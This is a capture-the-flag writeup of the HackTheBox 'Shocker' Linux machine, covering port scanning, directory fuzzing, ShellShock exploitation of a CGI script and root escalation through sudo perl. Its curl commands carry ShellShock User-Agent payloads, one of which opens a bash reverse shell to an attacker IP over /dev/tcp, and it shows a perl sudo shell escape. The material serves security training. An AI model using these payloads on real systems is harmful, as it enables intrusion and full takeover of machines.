---
title: "Shocker HackTheBox Writeup: Shellshock and Sudo Perl Abuse"
description: >-
  Shocker HackTheBox Easy Linux machine writeup covering ShellShock Attack
  (User-Agent), Abusing Sudoers Privilege (Perl), with practical enumeration,
  exploitation, foothold, and privilege escalation no
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - shocker
  - shellshock-attack-user-agent
  - abusing-sudoers-privilege-perl
  - penetration-testing
  - privilege-escalation
---

# Shocker

{% embed url="https://app.hackthebox.com/machines/Shocker" %}

{% hint style="warning" %}
**Skills:**

* ShellShock Attack (User-Agent)
* Abusing Sudoers Privilege (Perl)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/{1C430D9A-27F2-456F-9DBE-AC430ABF1E3D}.png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (918).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -n -Pn -sS -vvv --min-rate 5000 10.10.10.56 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{B6D4D233-0C4D-4B4F-96FF-75065F290B7A}.png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (80.2222)

<figure><img src="../../../.gitbook/assets/{58613390-EFD2-490E-B144-64A5B595CD40}.png" alt="" width="563"><figcaption></figcaption></figure>

Port version scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p80,2222 10.10.10.56 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (919).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (920).png" alt=""><figcaption></figcaption></figure>

#### Enumeration of directories

We use **WFuzz** to identify accessible directories:

```bash
wfuzz -c -t 200 --hc=404 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt http://10.10.10.56/FUZZ/ | grep -v "#"
```

<figure><img src="../../../.gitbook/assets/image (921).png" alt=""><figcaption></figcaption></figure>

This reveals the **cgi-bin** directory, often associated with exploitable scripts.

## Vulnerability ShellShock

#### Search for exploitable files

We filter for files with extensions like `.sh`, `.pl`, or `.cgi`:

```bash
wfuzz -c -t 200 --hc=404,403 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -z list,sh-pl-cgi http://10.10.10.56/cgi-bin/FUZZ.FUZ2Z
```

The **user.sh** file is identified. This script appears dynamic and may be vulnerable.

<figure><img src="../../../.gitbook/assets/image (922).png" alt=""><figcaption></figcaption></figure>

#### Vulnerability detection

We use the following Nmap script to test the vulnerability:

```bash
nmap --script http-shellshock --script-args uri=/cgi-bin/user.sh -p80 10.10.10.56
```

The scan confirms that the **user.sh** file is vulnerable to ShellShock.

<figure><img src="../../../.gitbook/assets/image (924).png" alt=""><figcaption></figcaption></figure>

#### Order fulfillment

To test command execution, we use **curl** with a malicious User-Agent:

```bash
curl -s -X GET "http://10.10.10.56/cgi-bin/user.sh" -H "User-Agent: () { :; }; echo; /usr/bin/whoami"
```

This returns the active username.

<figure><img src="../../../.gitbook/assets/image (925).png" alt=""><figcaption></figcaption></figure>

#### Reverse Shell

To get a reverse shell:

1. Listen on port 443:

```bash
nc -nlvp 443
```

2. Inject the following payload:

{% code overflow="wrap" %}
```bash
-H "User-Agent: () { :; }; echo; /bin/bash -c '/bin/bash -i >& /dev/tcp/10.10.14.7/443 0>&1'"
```
{% endcode %}

```bash
curl -s -X GET "http://10.10.10.56/cgi-bin/user.sh" -H "User-Agent: () { :; }; echo; /bin/bash -c '/bin/bash -i >& /dev/tcp/10.10.14.7/443 0>&1'"
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (926).png" alt=""><figcaption></figcaption></figure></div>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (927).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### Sudoers - Perl

When analyzing **Sudoers** rights, we notice that the user has permission to execute `perl` as **root**. This can be verified with the following command:

```bash
sudo -l 
```

<figure><img src="../../../.gitbook/assets/{C9C8788B-FA82-4310-8975-BB72BD892772}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation

To exploit this configuration and obtain a shell with root privileges, simply inject the following command:

{% embed url="https://gtfobins.github.io/gtfobins/perl/#sudo" %}

```bash
sudo /usr/bin/perl -e 'exec "/bin/sh";'
```

<figure><img src="../../../.gitbook/assets/image (928).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (929).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{432DFD2D-D92E-4AE4-9971-EF602F58FA92}.png" alt="" width="521"><figcaption></figcaption></figure>
